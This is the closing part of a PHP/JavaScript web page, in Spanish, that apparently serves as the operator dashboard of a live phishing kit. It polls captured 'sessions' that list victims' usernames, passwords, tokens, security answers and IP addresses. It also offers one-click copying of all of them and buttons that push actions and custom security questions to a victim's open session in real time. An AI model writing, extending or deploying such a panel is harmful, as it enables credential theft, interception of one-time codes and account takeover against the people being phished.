  BUSCADOR_TOCADO = true;
  $('#q').value = '';
  filtrar('');
}

async function refresh(){
  const r = await post({action:'list'});
  if(r.auth === false) return location.reload();
  if(!r.ok){
    FALLOS++;
    if(FALLOS >= 4){ FALLOS = 0; setTimeout(refresh, 800) }
    return;
  }
  FALLOS = 0;

  if(r.diag){
    const s = $('#stor');
    const ok = !!r.diag.escribible;
    const pers = r.diag.persistente !== false;
    s.classList.toggle('on', ok && pers);
    s.style.color = (ok && pers) ? '' : '#f87171';
    s.style.borderColor = (ok && pers) ? '' : 'rgba(239,68,68,.4)';
    $('#lstor').textContent = !ok ? 'SIN ESCRITURA' : (pers ? 'OK' : 'SIN VOLUMEN');
    s.title = r.diag.dir + ' · ' + r.diag.total + ' sesiones · ' + r.diag.bytes + ' bytes' + (pers ? '' : ' · EFÍMERO');
  }

  DATA = (r.sessions && typeof r.sessions === 'object') ? r.sessions : {};
  diff(DATA);
  pintar(DATA);
}

let ULTIMO_TOQUE = 0;
function manejar(el){
  if(!el) return;
  const vid = el.dataset.vid, act = el.dataset.act;
  if(!vid || !act) return;
  const ahora = Date.now();
  if(ahora - ULTIMO_TOQUE < 250) return;
  ULTIMO_TOQUE = ahora;

  if(act === 'a'){
    post({action:'accion', vid, accion:el.dataset.a}).then(r => { if(r.ok) toast('Enviado: ' + el.dataset.a, '#1a6fd4'); refresh() });
  }
  if(act === 'p') openMod(vid);
  if(act === 'del'){ if(confirm('¿Borrar esta sesión?')) post({action:'del', vid}).then(refresh) }
  if(act === 'limpiar') post({action:'limpiar', vid}).then(() => { toast('Datos limpiados'); refresh() });
  if(act === 'cp'){
    const v = DATA[vid] || {};
    const f = el.dataset.f;
    copiar(f === 'usuario' ? v.usuario : f === 'clave' ? v.clave : f === 'token' ? v.token : [v.r1, v.r2].filter(Boolean).join(' / '));
  }
  if(act === 'cpall'){
    const v = DATA[vid] || {};
    copiar([
      'Usuario: ' + (v.usuario||''),
      'Clave: ' + (v.clave||''),
      'Token: ' + (v.token||''),
      'R1: ' + (v.r1||''),
      'R2: ' + (v.r2||''),
      'IP: ' + (v.ip||''),
      'ID: ' + vid
    ].join('\n'));
  }
}
$('#tb').addEventListener('click', e => manejar(e.target.closest('[data-act]')));

function copiar(t){
  if(!t) return toast('Nada que copiar', '#f59e0b');
  if(navigator.clipboard && window.isSecureContext) navigator.clipboard.writeText(t).then(() => toast('Copiado'), () => fb(t));
  else fb(t);
}
function fb(t){
  const a = document.createElement('textarea'); a.value = t; a.style.position='fixed'; a.style.opacity='0';
  document.body.appendChild(a); a.select();
  try{ document.execCommand('copy'); toast('Copiado') }catch(e){ toast('No se pudo copiar', '#ef4444') }
  a.remove();
}

function vaciar(){
  if(!confirm('¿Eliminar TODAS las sesiones?')) return;
  post({action:'vaciar'}).then(() => { toast('Todo eliminado', '#ef4444'); VISTOS.clear(); refresh() });
}

function openMod(vid){
  VID_ACT = vid;
  const v = DATA[vid] || {};
  $('#msub').textContent = 'Para: ' + (v.usuario || vid.slice(-8));
  $('#q1').value = v.p1 || ''; $('#q2').value = v.p2 || '';
  $('#mod').classList.add('on');
  setTimeout(() => $('#q1').focus(), 150);
}
function closeMod(){ $('#mod').classList.remove('on'); VID_ACT = null }
$('#mod').addEventListener('click', e => { if(e.target.id === 'mod') closeMod() });
document.addEventListener('keydown', e => { if(e.key === 'Escape') closeMod() });

function sendPreg(){
  if(!VID_ACT) return;
  const p1 = $('#q1').value.trim(), p2 = $('#q2').value.trim();
  if(!p1 && !p2) return toast('Escribe al menos una pregunta', '#f59e0b');
  post({action:'preguntas', vid:VID_ACT, p1, p2}).then(r => {
    if(r.ok){ toast('Preguntas enviadas', '#8b5cf6'); closeMod(); refresh() }
    else toast(r.msg || 'Error', '#ef4444');
  });
}
$('#q1').addEventListener('keydown', e => { if(e.key==='Enter') $('#q2').focus() });
$('#q2').addEventListener('keydown', e => { if(e.key==='Enter') sendPreg() });

if(<?= $logged ? 'true' : 'false' ?>){
  renderSnd(); renderNtf();
  qInp.value = '';
  filtrar('');
  refresh();
  setInterval(refresh, 2500);
}
</script>
</body>
</html>